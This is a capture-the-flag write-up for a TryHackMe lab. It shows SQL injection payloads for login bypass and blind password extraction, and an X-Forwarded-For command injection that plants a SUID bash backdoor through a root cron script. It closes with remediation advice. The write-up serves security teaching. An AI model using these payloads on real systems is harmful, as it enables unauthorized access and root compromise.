# Kitty

**Platform:** TryHackMe
**Category:** Web — SQL injection → command injection privilege escalation

## Summary

Foothold comes from a login form vulnerable to SQL injection: an authentication bypass
confirms the flaw, then UNION-based injection extracts a valid user's password. Root
comes from a privileged log-processing script that passes an attacker-controlled HTTP
header straight into a shell — a command injection.

## Recon

```
nmap -sC -sV <ip>
22/tcp  open  ssh
80/tcp  open  http
```

Register a test account (`test:111111`) and study the login flow.

## Foothold — SQL injection

### 1. Confirm the injection (auth bypass)

Logging in as an existing username with a comment-terminated payload succeeds regardless
of the password:

```
username: test'-- -
```

This logs in as `test` with any password, confirming the username field is injectable and
the query is terminated early by the comment.

### 2. Find a real target user

```
username: kitty'-- -
```

This also logs in, confirming `kitty` exists as a real account.

### 3. Determine the column count / injectable columns

A UNION needs the right number of columns. Testing a placeholder string in each position
shows the query returns four columns and which ones are reflected into the app's logic:

```sql
' UNION SELECT 'a',2,3,4-- -
' UNION SELECT 1,'a',3,4-- -
' UNION SELECT 1,2,'a',4-- -
' UNION SELECT 1,2,3,'a'-- -
```

### 4. Enumerate the schema

```sql
' UNION SELECT 1,2,3,4 FROM information_schema.tables
  WHERE table_schema=database() AND table_name LIKE 'siteusers%'-- -
```

This returns successfully, confirming the `siteusers` table.

### 5. Extract the password (blind, character-prefix oracle)

Using `LIKE BINARY` against the `siteusers` row for `kitty` turns the login into a
true/false oracle — a successful login means the prefix matched. Extending the prefix one
character at a time recovers the password:

```sql
' UNION SELECT 1,2,3,4 FROM siteusers
  WHERE username='kitty' AND password LIKE BINARY 'L0ng_Liv3_KittY%'-- -
```

Recovered credential: `kitty : L0ng_Liv3_KittY`

```
ssh kitty@<ip>   # password: L0ng_Liv3_KittY
```

## Privilege escalation — command injection in a root log script

`linpeas` surfaces a root-owned script, `/opt/log_checker.sh`, that reads an IP from a
web-app log and echoes each line through a shell:

```sh
#!/bin/sh
while read ip; do
    /usr/bin/sh -c "echo $ip >> /root/logged"
done < /var/www/development/logged
cat /dev/null > /var/www/development/logged
```

`$ip` is unquoted and expanded inside `sh -c`, so any shell metacharacters in the logged
value are executed **as root**. The logged value comes from the `X-Forwarded-For` header
of requests to the app, which an attacker controls.

Inject a payload that copies `bash` and sets it SUID:

```bash
curl -sS localhost:8080/index.php \
  -d 'password=sleep' \
  -H "X-Forwarded-For: ;cp /bin/bash /tmp/bckdr && chmod 4755 /tmp/bckdr;"
```

When the root cron runs `log_checker.sh`, the payload executes. Then:

```bash
/tmp/bckdr -p    # -p preserves the SUID euid → root shell
```

## Remediation

- **Parameterized queries / prepared statements.** The login must never concatenate user
  input into SQL. This single fix removes both the auth bypass and the UNION extraction.
- **Store password hashes**, not comparable plaintext, so a `LIKE BINARY` oracle cannot
  recover secrets.
- **Never pass untrusted input to a shell.** In `log_checker.sh`, quote variables and
  avoid `sh -c` with interpolated data; better, process logs in a language that doesn't
  invoke a shell, and treat `X-Forwarded-For` as fully untrusted.
- Run log processing with least privilege rather than as root.
